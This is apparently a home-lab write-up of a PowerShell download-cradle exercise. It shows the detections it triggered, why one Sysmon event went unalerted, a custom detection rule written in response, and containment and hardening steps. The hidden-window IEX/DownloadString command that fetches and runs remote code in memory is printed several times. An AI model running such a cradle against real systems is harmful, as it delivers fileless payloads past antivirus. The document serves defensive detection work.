# 8. PowerShell download cradle (fileless execution)

**MITRE:** T1059.001 PowerShell (Execution) and T1105 Ingress Tool Transfer (Command and Control)  
**Target:** WIN11 (`192.168.64.3`)  
**Payload hosted on:** LINUX-EP (`192.168.64.4:8080`), the server I compromised earlier

I fetched a script over the network and ran it straight in memory with `Invoke-Expression`,
so nothing hit disk for antivirus to scan. I hosted the payload on LINUX-EP to keep the
chain going from the box I already controlled.

## Setup
I served a harmless payload from LINUX-EP with Python's built-in web server. It only prints
a message.
```bash
echo 'Write-Output "[lab] payload executed on $env:COMPUTERNAME as $(whoami)"' > update.ps1
python3 -m http.server 8080
```

## What I ran (on WIN11)
```powershell
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.64.4:8080/update.ps1')"
```
`-nop` skips the user profile, `-w hidden` hides the window and `IEX` runs the downloaded
text as code. The output was `[lab] payload executed on WIN11 as nt authority\system`, and
the web server logged `192.168.64.3 "GET /update.ps1" 200`.

## What happened (2026-12-17 20:14 UTC)
| Time (UTC) | agent | rule.id | level | source | what it caught |
|---|---|---|---|---|---|
| 20:14:16 | WIN11 | 91837 | 4 | PowerShell 4104 (script block) | `IEX(New-Object Net.WebClient).DownloadString('http://192.168.64.4:8080/update.ps1')` |
| 20:14:18 | LINUX-EP | 86601 | 3 | Suricata, SID 2034636 | `ET INFO Python SimpleHTTP ServerBanner`: `192.168.64.4:8080 → 192.168.64.3`, the Python web server answered |
| 20:14:19 | WIN11 | 91816 | 4 | PowerShell 4104 | the downloaded payload's own code, logged as it ran |
| - | WIN11 | - | - | Sysmon 1 (process create) | the hidden `powershell -nop -w hidden -c "IEX…"` process, logged on the host but no alert |

The cradle only came in at level 4, the same as a routine admin script, so it would have
been buried in a real queue.

## Why the Sysmon event never alerted
Sysmon logged the process with its full command line, so I exported that event and traced
it through the ruleset. It matched built-in rule 92028 "Powershell executed script" at
level 0, because that rule fires on any PowerShell command line containing `.ps1` and my
payload URL ended in `update.ps1`. A level-0 match means no alert, and it also stops sibling
rules from evaluating the event.

I fixed it with custom rule `100110` (level 12), chained under 92028/92027 and the Sysmon
process-creation base rule so the built-in rules can't swallow it.
```xml
<rule id="100110" level="12">
  <if_sid>61603, 92027, 92028</if_sid>
  <field name="win.eventdata.image" type="pcre2">(?i)\\(powershell|pwsh)\.exe$</field>
  <field name="win.eventdata.commandLine" type="pcre2">(?i)^(?=.*\b(iex|invoke-expression)\b)(?=.*(downloadstring|downloadfile|downloaddata|invoke-webrequest|\biwr\b|net\.webclient)).*</field>
  <description>Lab: PowerShell download cradle (download + in-memory execution): $(win.eventdata.commandLine)</description>
  <mitre><id>T1059.001</id><id>T1105</id></mitre>
</rule>
```
I made it require both a download method and in-memory execution (`IEX`) to keep false
positives down, so a plain `Invoke-WebRequest` from an admin won't trip it. Re-running the
attack at 20:19:07 UTC gave me:
```
rule.id = 100110   level = 12
Lab: PowerShell download cradle (download + in-memory execution): "C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.64.4:8080/update.ps1')"
```

## What the sources gave me
- Script-block logging (4104) was my strongest source. It recorded the code as PowerShell
  ran it, including what only ever lived in memory. I'd turned it on during the build, and
  that's what made the payload itself visible.
- Sysmon Event 1 gave me the process view (hidden window, `-nop`, parent process, user).
- Suricata flagged the payload server from the network side, so I had two independent
  sources pointing at `192.168.64.4`.

## My response
- **Verdict:** true positive. Remote code downloaded and run in memory as SYSTEM.
- **Contain:** isolate WIN11 and block `192.168.64.4:8080`.
- **Scope:** pull `update.ps1` from the server or the 4104 logs and analyze it, hunt for the
  same command line or URL on other endpoints, and check for follow-on persistence (#9).
- **Harden:** keep script-block logging on, use Constrained Language Mode or AppLocker/WDAC
  for PowerShell, and restrict workstation egress to approved proxies.
